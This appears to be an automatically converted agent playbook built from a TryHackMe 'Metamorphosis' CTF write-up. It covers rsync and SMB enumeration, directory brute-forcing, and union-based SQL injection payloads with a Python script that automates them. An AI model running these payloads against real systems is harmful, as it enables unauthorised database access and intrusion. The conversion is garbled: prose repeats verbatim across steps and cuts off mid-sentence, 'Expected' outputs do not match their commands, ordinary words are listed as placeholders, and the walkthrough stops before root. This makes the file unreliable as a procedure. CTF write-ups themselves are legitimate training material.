---
id: challenge-metamorphosis-c139be
name: Metamorphosis
description: Welcome to my another writeup! In this TryHackMe Metamorphosis room, you'll learn: Enumerating rsync, RCE (Remote Code Execution) via Union-based SQL injection, sniffing local loopback traffic and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [metamorphosis, sql_injection, tryhackme]
tools: [gobuster, ffuf, curl, wget, netcat, socat, python, file, wireshark, tcpdump, dig]
artifacts: [.ini]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-abe3d24c7b0f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec]
---
# Metamorphosis

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-abe3d24c7b0f.json` (`TECH-EEB3D2C8BBA186BE`)
**Source validation:** `imported`

## When to use

- Metamorphosis
- sql_injection
- TryHackMe

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 5 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | Apache httpd 2.4.29 ((Ubuntu)) 139,445 | Samba smbd 3.X - 4.X 873 | rsync

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 f70f0a1850780710f232d1603040d4be (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDjT/lRIkM7TFdpO6bwrOH8B0fB1kVslwfc/jdO+

### 2. SMB on Port 445

Listing all shares via CrackMapExec: Nothing weird. Enumerating SMB via enum4linux: Found local user: tom

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# /opt/cme smb $RHOSTS -u '' -p '' --shares
SMB         {target_ip}    445    INCOGNITO        [*] Windows 6.1 (name:INCOGNITO) (domain:) (signing:False) (SMBv1:True)
SMB         {target_ip}    445    INCOGNITO        [+] \:
SMB         {target_ip}    445    INCOGNITO        [+] Enumerated shares
SMB         {target_ip}    445    INCOGNITO        Share           Permissions     Remark
SMB         {target_ip}    445    INCOGNITO        -----           -----------     ------
SMB         {target_ip}    445    INCOGNITO        print$                          Printer Drivers
SMB         {target_ip}    445    INCOGNITO        IPC$                            IPC Service (incognito server (Samba, Ubuntu))
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# enum4linux $RHOSTS [...] [+] Enumerating users using SID S-1-22-1 and logon username '', password '' S-1-22-1-1000 Unix User\tom (Local User) [...]

### 3. Rsync on Port 873

Manual enumeration: (From HackTricks) Found module: Conf Listing share folder Conf: Hmm... Let's copy all files to our attacker machine: Found user tom's password? We also found that there is a MySQL config file. Maybe the web application is using MySQL as the DBMS (Database Management System)? Try to upload a file: Looks like we can upload any file?

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# nc -nv $RHOSTS 873
(UNKNOWN) [{target_ip}] 873 (rsync) open
@RSYNCD: 31.0
@RSYNCD: 31.0
#list
Conf           	All Confs
@RSYNCD: EXIT
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# rsync -av --list-only rsync://$RHOSTS/Conf receiving incremental file list drwxrwxrwx 4,096 2021/04/10 16:03:08 . -rw-r--r-- 4,620 2021/04/09 16:01:22 access.conf -rw-r--r-- 1,341 2021/04/09 15:56:12 bluezone.ini -rw-r--r-- 2,969 2021/04/09 16:02:24 debconf.conf -rw-r--r-- 332 2021/04/09 16:01:38 ldap.conf -rw-r--r-- 94,404 2021/04/09 16:21:57 lvm.conf -rw-r--r-- 9,005 2021/04/09 15:58:40 mysql.ini -rw-r--r-- 70,207 2021/04/09 15:56:56 php.ini -

### 4. HTTP on Port 80

Adding a new host to /etc/hosts: Home page: A default page of Apache installation. Let's use gobuster to enumerate hidden files and directories: Found hidden directory: /admin /admin: Hmm.. Fake 403 Forbidden? Also, there is a HTML comment: Enumerating /admin: Found hidden file: /config.php Armed with above information, maybe we can upload a webapp.ini config file in rsync, then gain access to the admin page? Let's try that! After some googling, I found this GitHub issues: And then take a look a

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# echo "$RHOSTS metamorphosis.thm" >> /etc/hosts
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# gobuster dir -u http://metamorphosis.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] /index.php (Status: 200) [Size: 10818] /.htaccess (Status: 403) [Size: 282] /. (Status: 200) [Size: 10818] /.html (Status: 403) [Size: 282] /.php (Status: 403) [Size: 282] /.htpasswd (Status: 403) [Size: 282] /.htm (Status: 403) [Size: 282] /.htpasswds (Status: 403) [Size: 282] /.htgroup (Status: 403) [Size: 282] /wp-forum.php

### 5. HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: Home page: A default page of Apache installation. Let's use gobuster to enumerate hidden files and directories: Found hidden directory: /admin /admin: Hmm.. Fake 403 Forbidden? Also, there is a HTML comment: Enumerating /admin: Found hidden file: /config.php Armed with above information, maybe we can upload a webapp.ini config file in rsync, then gain access to the admin page? Let's try that! After some googling, I found this GitHub issues: And then take a look a

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# curl -vv http://metamorphosis.thm/admin/
*   Trying {target_ip}:80...
* Connected to metamorphosis.thm ({target_ip}) port 80 (#0)
GET /admin/ HTTP/1.1
Host: metamorphosis.thm
User-Agent: curl/7.86.0
Accept: */*
>
* Mark bundle as not supporting multiuse
 403 Forbidden
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# gobuster dir -u http://metamorphosis.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] /index.php (Status: 200) [Size: 10818] /.htaccess (Status: 403) [Size: 282] /. (Status: 200) [Size: 10818] /.html (Status: 403) [Size: 282] /.php (Status: 403) [Size: 282] /.htpasswd (Status: 403) [Size: 282] /.htm (Status: 403) [Size: 282] /.htpasswds (Status: 403) [Size: 282] /.htgroup (Status: 403) [Size: 282] /wp-forum.php

### 6. HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: Home page: A default page of Apache installation. Let's use gobuster to enumerate hidden files and directories: Found hidden directory: /admin /admin: Hmm.. Fake 403 Forbidden? Also, there is a HTML comment: Enumerating /admin: Found hidden file: /config.php Armed with above information, maybe we can upload a webapp.ini config file in rsync, then gain access to the admin page? Let's try that! After some googling, I found this GitHub issues: And then take a look a Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# gobuster dir -u http://metamorphosis.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 [...] /index.php (Status: 200) [Size: 10818] /.htaccess (Status: 403) [Size: 282] /. (Status: 200) [Size: 10818] /.html (Status: 403) [Size: 282] /.php (Status: 403) [Size: 282] /.htpasswd (Status: 403) [Size: 282] /.htm (Status: 403) [Size: 282] /.htpasswds (Status: 403) [Size: 282] /.htgroup (Status: 403) [Size: 282] /wp-forum.php

### 7. Initial Foothold

Let's do it manually: After some testing, I found that we can use " to break out of the SQL query, then use OR 1=1 to always evaluate true, and finally use -- - to comment out the reset of the query. Hence, it's vulnerable to SQL injection! But which type of SQL injection? Union-based? Blind-based? Let's test for Union-based: It worked! Now we found that it's vulnerable to Union-based SQL injection, it has 3 columns, and column 2, 3 accepts string data type. To automate things, I'll write a pyth

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# curl http://metamorphosis.thm/admin/config.php --data-urlencode 'username=" OR 1=1-- -'
Username Passwordtom {Redacted}
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,"string3"-- - [*] Payload result: string3 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,@@version-- - [*] Payload result: 5.7.34-0ubuntu0.18.04.1 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,database()-- - [*] Payload result: db ... ┌──(r

### 8. Initial Foothold (command 2)

Let's do it manually: After some testing, I found that we can use " to break out of the SQL query, then use OR 1=1 to always evaluate true, and finally use -- - to comment out the reset of the query. Hence, it's vulnerable to SQL injection! But which type of SQL injection? Union-based? Blind-based? Let's test for Union-based: It worked! Now we found that it's vulnerable to Union-based SQL injection, it has 3 columns, and column 2, 3 accepts string data type. To automate things, I'll write a pyth

```bash
┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis]
└─# curl http://metamorphosis.thm/admin/config.php --data-urlencode 'username=" UNION ALL SELECT "string1","string2","string3"-- -'
Username Passwordstring2 string3
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,"string3"-- - [*] Payload result: string3 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,@@version-- - [*] Payload result: 5.7.34-0ubuntu0.18.04.1 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,database()-- - [*] Payload result: db ... ┌──(r

### 9. Initial Foothold (command 3)

Let's do it manually: After some testing, I found that we can use " to break out of the SQL query, then use OR 1=1 to always evaluate true, and finally use -- - to comment out the reset of the query. Hence, it's vulnerable to SQL injection! But which type of SQL injection? Union-based? Blind-based? Let's test for Union-based: It worked! Now we found that it's vulnerable to Union-based SQL injection, it has 3 columns, and column 2, 3 accepts string data type. To automate things, I'll write a pyth

```python
#!/usr/bin/env python3

import requests

class exploit():
    def __init__(self, url):
        self.url = url
        
    def sendRequest(self, payload):
        queryData = {
            'username': payload
        }

        requestResult = requests.post(self.url, data=queryData)
        listRequestText = requestResult.text.split('')
        payloadResult = listRequestText[2:]

        print(f'[*] Payload: {payload}')
        print('[*] Payload result:')

        # Check only has 1 result
        if len(listRequestText) == 2:
            print(listRequestText[1].split('')[0].strip())
        # If it has multiple results, print them all
        else:
            for item in payloadResult:
                print(item.split('')[0].strip())

def main():
    url = 'http://metamorphosis.thm/admin/config.php'
    Exploit = exploit(url)

    payload = '''" UNION ALL SELECT NULL,NULL,"string3"-- -'''
    Exploit.sendRequest(payload)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,"string3"-- - [*] Payload result: string3 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,@@version-- - [*] Payload result: 5.7.34-0ubuntu0.18.04.1 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Metamorphosis] └─# python3 user_query.py [*] Payload: " UNION ALL SELECT NULL,NULL,database()-- - [*] Payload result: db ... ┌──(r

### 10. www-data to root

Let's do some basic enumerations! System users: Found system user: tom Kernel version: Listening ports: Found localhost port: 1027, 3306 Found MySQL credentials: Let's dig deeper to port 1027! By using nc to connect to port 1027, we found that it's a HTTP service. Let's send a raw GET request to /: Cool. However, before using chisel to do port forwarding, let's use LinPEAS: I can sniff traffic with tcpdump? I also run pspy on the target machine: Looks like every 2 minutes, /root/req.sh sh script

```bash
www-data@incognito:/var/www/html$ uname -a;cat /etc/issue
Linux incognito 4.15.0-144-generic #148-Ubuntu SMP Sat May 8 02:33:43 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
Ubuntu 18.04.5 LTS \n \l
```

**Expected:** www-data@incognito:/var/www/html$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash tom:x:1000:1001::/home/tom:/bin/bash www-data@incognito:/var/www/html$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Apr 10 2021 . drwxr-xr-x 24 root root 4.0K Jun 9 2021 .. drwxr-xr-x 5 tom tom 4.0K Jun 9 2021 tom ... www-data@incognito:/var/www/html$ nc -nv 127.0.0.1 1027 Connection to 127.0.0.1 1027 port [tcp/*] succeeded! GET / HTTP/1.1 HTTP/1.0 200 OK Content-Type: text/html; charset=u

### 11. www-data to root (command 2)

Let's do some basic enumerations! System users: Found system user: tom Kernel version: Listening ports: Found localhost port: 1027, 3306 Found MySQL credentials: Let's dig deeper to port 1027! By using nc to connect to port 1027, we found that it's a HTTP service. Let's send a raw GET request to /: Cool. However, before using chisel to do port forwarding, let's use LinPEAS: I can sniff traffic with tcpdump? I also run pspy on the target machine: Looks like every 2 minutes, /root/req.sh sh script

```bash
www-data@incognito:/var/www/html$ netstat -tunlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:445             0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:1027          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:873             0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:139             0.0.0.0:*               LISTEN      -
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp6       0      0 :::445                  :::*                    LISTEN      -
tcp6       0      0 :::873                  :::*                    LISTEN      -
tcp6       0      0 :::139                  :::*                    LISTEN      -
tcp6       0      0 :::80                   :::*                    LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
udp        0      0 {target_ip}:53           0.0.0.0:*                           -
udp        0      0 {target_ip}:68         0.0.0.0:*                           -
udp        0      0 {target_ip}:137       0.0.0.0:*                           -
udp        0      0 {target_ip}:137        0.0.0.0:*                           -
udp        0      0 0.0.0.0:137             0.0.0.0:*                           -
udp        0      0 {target_ip}:138       0.0.0.0:*                           -
udp        0      0 {target_ip}:138        0.0.0.0:*                           -
udp        0      0 0.0.0.0:138             0.0.0.0:*                           -
```

**Expected:** www-data@incognito:/var/www/html$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash tom:x:1000:1001::/home/tom:/bin/bash www-data@incognito:/var/www/html$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Apr 10 2021 . drwxr-xr-x 24 root root 4.0K Jun 9 2021 .. drwxr-xr-x 5 tom tom 4.0K Jun 9 2021 tom ... www-data@incognito:/var/www/html$ nc -nv 127.0.0.1 1027 Connection to 127.0.0.1 1027 port [tcp/*] succeeded! GET / HTTP/1.1 HTTP/1.0 200 OK Content-Type: text/html; charset=u

### 12. www-data to root (command 3)

Let's do some basic enumerations! System users: Found system user: tom Kernel version: Listening ports: Found localhost port: 1027, 3306 Found MySQL credentials: Let's dig deeper to port 1027! By using nc to connect to port 1027, we found that it's a HTTP service. Let's send a raw GET request to /: Cool. However, before using chisel to do port forwarding, let's use LinPEAS: I can sniff traffic with tcpdump? I also run pspy on the target machine: Looks like every 2 minutes, /root/req.sh sh script

```bash
www-data@incognito:/var/www/html$ head -n 5 admin/config.php
<?php
$ini = parse_ini_file('/var/confs/webapp.ini');
if($ini['env']=='dev'){
$query=$_POST["username"];
$mysqli = new mysqli("localhost","dev","{Redacted}","db");
```

**Expected:** www-data@incognito:/var/www/html$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash tom:x:1000:1001::/home/tom:/bin/bash www-data@incognito:/var/www/html$ ls -lah /home total 12K drwxr-xr-x 3 root root 4.0K Apr 10 2021 . drwxr-xr-x 24 root root 4.0K Jun 9 2021 .. drwxr-xr-x 5 tom tom 4.0K Jun 9 2021 tom ... www-data@incognito:/var/www/html$ nc -nv 127.0.0.1 1027 Connection to 127.0.0.1 1027 port [tcp/*] succeeded! GET / HTTP/1.1 HTTP/1.0 200 OK Content-Type: text/html; charset=u

## Placeholders to review

`RHOSTS`, `SMB`, `INCOGNITO`, `IPC`, `UNKNOWN`, `RSYNCD`, `EXIT`, `GET`, `UNION`, `ALL`, `SELECT`, `NULL`, `SMP`, `UTC`, `GNU`, `LTS`, `PID`, `LISTEN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
